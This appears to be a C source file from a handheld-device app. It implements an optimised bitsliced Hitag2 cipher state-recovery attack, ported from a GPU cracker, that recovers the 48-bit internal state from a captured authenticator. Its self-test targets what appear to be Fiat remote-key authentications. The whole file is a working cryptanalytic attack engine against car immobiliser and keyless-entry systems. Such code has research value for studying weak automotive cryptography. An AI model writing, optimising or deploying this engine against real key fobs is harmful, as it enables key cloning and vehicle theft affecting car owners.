#include "hitag2_hell.h"

#include <string.h>

// Compute-bound bitslice state-recovery hot loop. FAPs build -Os; force -O3 so
// the filter/LFSR word math is speed-optimised. This engine is a single-core
// port of the proven GPU kernel (h2crack_cuda.py) and shares its standard
// (LSB-first) Hitag2 numbering; the key difference from the previous firmware
// engine is that the early LFSR-output bits are DERIVED each round instead of
// being guessed as free variables and verified, which is the bulk of the
// speedup. Results are bit-reversed back into the firmware (MSB-first)
// Hitag2State before being emitted, so downstream key inversion is unchanged.
#pragma GCC optimize("O3", "no-strict-aliasing")

typedef uint32_t bitslice_t;
#define BS_WIDTH 32U
#define ONES 0xFFFFFFFFu
#define SPLAT(bit) ((bitslice_t)((bit) ? ONES : 0u))

#define STATE_ARR_LEN 80U

// Boolean filter/LFSR in the GPU kernel's numbering. FA/FB/FC are the branchless
// Hitag2 filter sub-functions; the leading ~ matches the reference tables.
#define FA(a, b, c, d) ((bitslice_t) ~(((a | b) & c) ^ (a | d) ^ b))
#define FB(a, b, c, d) ((bitslice_t) ~(((d | c) & (a ^ b)) ^ (d | a | b)))
#define FC(a, b, c, d, e) \
    ((bitslice_t) ~((((((c ^ e) | d) & a) ^ b) & (c ^ b)) ^ (((d ^ e) | a) & ((d ^ b) | c))))

#define FILT(s, n)                                 \
    FC(FA(s[(n) + 2], s[(n) + 3], s[(n) + 5], s[(n) + 6]),       \
       FB(s[(n) + 8], s[(n) + 12], s[(n) + 14], s[(n) + 15]),    \
       FB(s[(n) + 17], s[(n) + 21], s[(n) + 23], s[(n) + 26]),   \
       FB(s[(n) + 28], s[(n) + 29], s[(n) + 31], s[(n) + 33]),   \
       FA(s[(n) + 34], s[(n) + 43], s[(n) + 44], s[(n) + 46]))

#define LFSR(s, i)                                                                        \
    (s[i] ^ s[(i) + 2] ^ s[(i) + 3] ^ s[(i) + 6] ^ s[(i) + 7] ^ s[(i) + 8] ^ s[(i) + 16] ^ \
     s[(i) + 22] ^ s[(i) + 23] ^ s[(i) + 26] ^ s[(i) + 30] ^ s[(i) + 41] ^ s[(i) + 42] ^   \
     s[(i) + 43] ^ s[(i) + 46] ^ s[(i) + 47])

#define EXPAND_MASK ((uint64_t)0x5806b4a2d16cULL)
#define KS(n) SPLAT((target >> (31u - (n))) & 1u)

static const uint64_t INV_MASK = (0xce0044c101cdULL >> 1) | (1ULL << 47);

static inline uint64_t bitrev48(uint64_t x) {
    // Cold path: only runs per final surviving candidate, not per l0. Keep it
    // portable and simple so it compiles identically on host and ARM.
    uint64_t r = 0;
    for(uint8_t i = 0; i < 48U; i++)
        if((x >> i) & 1ULL) r |= (1ULL << (47U - i));
    return r;
}

static void emit_candidate(Hitag2HellResult* result, uint64_t s48_gpu) {
    // bridge the GPU (LSB-first) state into the firmware (MSB-first) Hitag2State
    uint64_t state31 = bitrev48(s48_gpu);
    for(uint32_t i = 0; i < result->candidate_count; i++) {
        if(result->candidates[i] == state31) return;
    }
    if(result->candidate_count >= HITAG2_HELL_MAX_CANDIDATES) {
        result->overflow = true;
        return;
    }
    result->candidates[result->candidate_count++] = state31;
}

// Destination bit positions of the 20 layer-0 bits within the 48-bit state,
// precomputed once from EXPAND_MASK. Replaces a 48-iteration masked loop per l0
// with a flat 20-iteration deposit.
static uint8_t g_expand_shift[20];
static bool g_expand_ready = false;

static void expand_l0_init(void) {
    uint8_t src = 0;
    for(uint8_t dst = 0; dst < 48U && src < 20U; dst++) {
        if((EXPAND_MASK >> dst) & 1ULL) g_expand_shift[src++] = dst;
    }
    g_expand_ready = true;
}

static uint64_t expand_l0(uint32_t i0) {
    uint64_t s = 0;
    for(uint8_t k = 0; k < 20U; k++) {
        s |= ((uint64_t)((i0 >> k) & 1u)) << g_expand_shift[k];
    }
    return s;
}

// Scalar forms of the Hitag2 filter sub-functions (single-bit inputs), used only
// for the round-0 prefilter below.
static inline uint32_t fa_bit(uint32_t a, uint32_t b, uint32_t c, uint32_t d) {
    return (~(((a | b) & c) ^ (a | d) ^ b)) & 1u;
}
static inline uint32_t fb_bit(uint32_t a, uint32_t b, uint32_t c, uint32_t d) {
    return (~(((d | c) & (a ^ b)) ^ (d | a | b))) & 1u;
}
static inline uint32_t fc_bit(uint32_t a, uint32_t b, uint32_t c, uint32_t d, uint32_t e) {
    return (~((((((c ^ e) | d) & a) ^ b) & (c ^ b)) ^ (((d ^ e) | a) & ((d ^ b) | c)))) & 1u;
}

// The round-0 filter output is fully determined by the 20 layer-0 bits (all 48
// state bits are fixed scalars at round 0), so it can reject ~half of all
// candidates before the bitslice search runs. Compute it directly from the
// candidate word instead of building and filtering the full 80-word bitslice
// array for every one of the 2^20 l0 values.
#define CB(n) ((uint32_t)((cand >> (n)) & 1ULL))
static uint32_t l0_filter(uint64_t cand) {
    uint32_t a = fa_bit(CB(2), CB(3), CB(5), CB(6));
    uint32_t b = fb_bit(CB(8), CB(12), CB(14), CB(15));
    uint32_t c = fb_bit(CB(17), CB(21), CB(23), CB(26));
    uint32_t d = fb_bit(CB(28), CB(29), CB(31), CB(33));
    uint32_t e = fa_bit(CB(34), CB(43), CB(44), CB(46));
    return fc_bit(a, b, c, d, e);
}
#undef CB

static void kernel_cand(uint32_t target, uint64_t cand, Hitag2HellResult* result) {
    bitslice_t s[STATE_ARR_LEN];
    for(uint8_t b = 0; b < 48U; b++) s[b] = ((cand >> b) & 1ULL) ? ONES : 0u;
    for(uint8_t b = 48; b < STATE_ARR_LEN; b++) s[b] = 0u;

    s[4] = 0xAAAAAAAAu;
    s[7] = 0xCCCCCCCCu;
    s[9] = 0xF0F0F0F0u;
    s[13] = 0xFF00FF00u;
    s[16] = 0xFFFF0000u;

    for(uint32_t pass_idx = 0; pass_idx < 8u; pass_idx++) {
        uint32_t base = pass_idx << 5;
        s[18] = SPLAT((base >> 5) & 1u);
        s[22] = SPLAT((base >> 6) & 1u);
        s[24] = SPLAT((base >> 7) & 1u);

        for(uint32_t i1 = 0; i1 < 128u; i1++) {
            s[27] = SPLAT(i1 & 1u);
            s[30] = SPLAT((i1 >> 1) & 1u);
            s[32] = SPLAT((i1 >> 2) & 1u);
            s[35] = SPLAT((i1 >> 3) & 1u);
            s[45] = SPLAT((i1 >> 4) & 1u);
            s[47] = SPLAT((i1 >> 5) & 1u);
            s[48] = SPLAT((i1 >> 6) & 1u);

            bitslice_t sv = ~(FILT(s, 1) ^ KS(1));
            if(sv == 0u) continue;

            for(uint32_t i2 = 0; i2 < 32u; i2++) {
                s[10] = SPLAT(i2 & 1u);
                s[19] = SPLAT((i2 >> 1) & 1u);
                s[25] = SPLAT((i2 >> 2) & 1u);
                s[36] = SPLAT((i2 >> 3) & 1u);
                s[49] = SPLAT((i2 >> 4) & 1u);

                bitslice_t sv2 = sv & ~(FILT(s, 2) ^ KS(2));
                if(sv2 == 0u) continue;
                s[50] = LFSR(s, 2);

                for(uint32_t i3 = 0; i3 < 8u; i3++) {
                    s[11] = SPLAT(i3 & 1u);
                    s[20] = SPLAT((i3 >> 1) & 1u);
                    s[37] = SPLAT((i3 >> 2) & 1u);

                    bitslice_t sv3 = sv2 & ~(FILT(s, 3) ^ KS(3));
                    if(sv3 == 0u) continue;
                    s[51] = LFSR(s, 3);
                    s[52] = LFSR(s, 4);
                    s[53] = LFSR(s, 5);
                    s[54] = LFSR(s, 6);
                    s[55] = LFSR(s, 7);

                    for(uint32_t i4 = 0; i4 < 2u; i4++) {
                        s[38] = SPLAT(i4);
                        bitslice_t sv4 = sv3 & ~(FILT(s, 4) ^ KS(4));
                        if(sv4 == 0u) continue;
                        for(uint32_t i5 = 0; i5 < 2u; i5++) {
                            s[39] = SPLAT(i5);
                            bitslice_t sv5 = sv4 & ~(FILT(s, 5) ^ KS(5));
                            if(sv5 == 0u) continue;
                            for(uint32_t i6 = 0; i6 < 2u; i6++) {
                                s[40] = SPLAT(i6);
                                bitslice_t sv6 = sv5 & ~(FILT(s, 6) ^ KS(6));
                                if(sv6 == 0u) continue;
                                for(uint32_t i7 = 0; i7 < 2u; i7++) {
                                    s[41] = SPLAT(i7);
                                    bitslice_t sv7 = sv6 & ~(FILT(s, 7) ^ KS(7));
                                    if(sv7 == 0u) continue;
                                    for(uint32_t i8 = 0; i8 < 2u; i8++) {
                                        s[42] = SPLAT(i8);
                                        bitslice_t sv8 = sv7 & ~(FILT(s, 8) ^ KS(8));
                                        if(sv8 == 0u) continue;
                                        sv8 &= ~(FILT(s, 9) ^ KS(9));
                                        if(sv8 == 0u) continue;

                                        bitslice_t svR = sv8;
                                        s[56] = LFSR(s, 8);
                                        for(uint32_t st = 10u; st < 32u; st++) {
                                            s[48u + st - 2u] = LFSR(s, st - 2u);
                                            svR &= ~(FILT(s, st) ^ KS(st));
                                            if(svR == 0u) break;
                                        }
                                        if(svR == 0u) continue;

                                        while(svR) {
                                            uint8_t lane = (uint8_t)__builtin_ctz(svR);
                                            svR &= svR - 1u;
                                            uint64_t lo = 0;
                                            for(uint8_t b = 0; b < 48U; b++)
                                                lo |= (uint64_t)((s[b] >> lane) & 1u) << b;
                                            uint32_t ext01 = ((s[48] >> lane) & 1u) |
                                                             (((s[49] >> lane) & 1u) << 1);
                                            uint64_t s48 = (lo >> 2) | ((uint64_t)ext01 << 46);
                                            uint64_t m;
                                            m = s48 & INV_MASK;
                                            m ^= m >> 32; m ^= m >> 16; m ^= m >> 8;
                                            m ^= m >> 4; m ^= m >> 2; m ^= m >> 1;
                                            s48 = ((s48 << 1) | (m & 1ULL)) & ((1ULL << 48) - 1);
                                            m = s48 & INV_MASK;
                                            m ^= m >> 32; m ^= m >> 16; m ^= m >> 8;
                                            m ^= m >> 4; m ^= m >> 2; m ^= m >> 1;
                                            s48 = ((s48 << 1) | (m & 1ULL)) & ((1ULL << 48) - 1);
                                            emit_candidate(result, s48);
                                            if(result->overflow) return;
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }
}

bool hitag2_hell_recover(
    uint32_t authenticator,
    const Hitag2HellConfig* config,
    Hitag2HellResult* result) {
    if(!result) return false;
    memset(result, 0, sizeof(*result));

    if(!g_expand_ready) expand_l0_init();

    const uint32_t l0_full = 1U << 20;
    uint32_t l0_start = 0;
    uint32_t l0_end = l0_full;
    if(config && config->l0_end > 0) {
        l0_start = config->l0_start;
        l0_end = config->l0_end;
        if(l0_end > l0_full) l0_end = l0_full;
    }
    const uint32_t l0_total = l0_end - l0_start;

    const uint32_t progress_step = 256U; // per-l0 is fast now; fire the UI yield less often
    uint32_t next_progress = l0_start + progress_step;
    uint32_t t_start = 0;
    if(config && config->timeout_ms > 0 && config->now_ms_cb) t_start = config->now_ms_cb();

    const uint32_t ks0 = (authenticator >> 31) & 1u;
    uint64_t tested = 0;

    for(uint32_t i0 = l0_start; i0 < l0_end; i0++) {
        if(config && config->cancel && *config->cancel) {
            result->cancelled = true;
            break;
        }

        uint64_t cand = expand_l0(i0);
        tested++;
        if(l0_filter(cand) != ks0) continue;

        kernel_cand(authenticator, cand, result);
        if(result->overflow) break;

        if(i0 >= next_progress) {
            next_progress += progress_step;
            uint8_t pct =
                (uint8_t)(l0_total ? ((uint64_t)(i0 - l0_start) * 100U / l0_total) : 100U);
            if(config && config->progress_cb) {
                if(!config->progress_cb(pct, tested, config->progress_ctx)) {
                    result->cancelled = true;
                    break;
                }
            }
            if(config && config->timeout_ms > 0 && config->now_ms_cb) {
                uint32_t now = config->now_ms_cb();
                if((now - t_start) >= config->timeout_ms) {
                    result->timed_out = true;
                    break;
                }
            }
        }
    }

    result->states_tested_total = tested;
    return result->candidate_count > 0;
}

static const uint8_t k_hell_self_test_keys[8][6] = {
    {0xB7U, 0x92U, 0x80U, 0xAEU, 0xCCU, 0x37U},
    {0xD4U, 0x24U, 0x28U, 0xF7U, 0xD9U, 0x66U},
    {0x4DU, 0x34U, 0x3FU, 0xD4U, 0xE7U, 0xB6U},
    {0x6DU, 0x6BU, 0xF2U, 0x1DU, 0x3AU, 0x1AU},
    {0xA3U, 0xF3U, 0xACU, 0xF7U, 0xB9U, 0x10U},
    {0x4DU, 0x49U, 0x4BU, 0x52U, 0x4FU, 0x4EU},
    {0xCDU, 0x49U, 0x4BU, 0x52U, 0x4FU, 0x4EU},
    {0x33U, 0xFAU, 0x2FU, 0xCDU, 0xC3U, 0x3BU},
};

// GPU-numbering layer-0 index for a known firmware-numbering state31.
static uint32_t gpu_l0_index(uint64_t state31) {
    uint64_t gpu_state = bitrev48(state31);
    uint32_t idx = 0;
    uint8_t src = 0;
    for(uint8_t dst = 0; dst < 48U; dst++) {
        if((EXPAND_MASK >> dst) & 1ULL) {
            if((gpu_state >> dst) & 1ULL) idx |= (1u << src);
            src++;
        }
    }
    return idx;
}

bool hitag2_hell_self_test(void) {
    uint32_t seed = 0xC0FFEE01U;
    for(uint8_t k = 0; k < 8U; k++) {
        const uint8_t* key = k_hell_self_test_keys[k];
        seed = seed * 1664525U + 1013904223U;
        uint32_t uid = seed;
        seed = seed * 1664525U + 1013904223U;
        uint8_t button = (uint8_t)(seed & 0xFU);
        uint16_t control = (uint16_t)((seed >> 4) & 0x3FFU);
        seed = seed * 1664525U + 1013904223U;
        uint32_t epoch = seed & 0x3FFFFU;

        uint32_t auth = hitag2_fiat_full_auth(uid, button, control, key, epoch);
        Hitag2State true_s31 = hitag2_fiat_init_phase(uid, button, control, key, epoch);
        uint32_t correct_l0 = gpu_l0_index(true_s31);

        Hitag2HellResult result;
        Hitag2HellConfig cfg = {0};
        cfg.l0_start = correct_l0;
        cfg.l0_end = correct_l0 + 1U;
        (void)hitag2_hell_recover(auth, &cfg, &result);

        bool matched = false;
        for(uint32_t i = 0; i < result.candidate_count; i++) {
            if(result.candidates[i] == true_s31) {
                matched = true;
                break;
            }
        }
        if(!matched) return false;
    }
    return true;
}
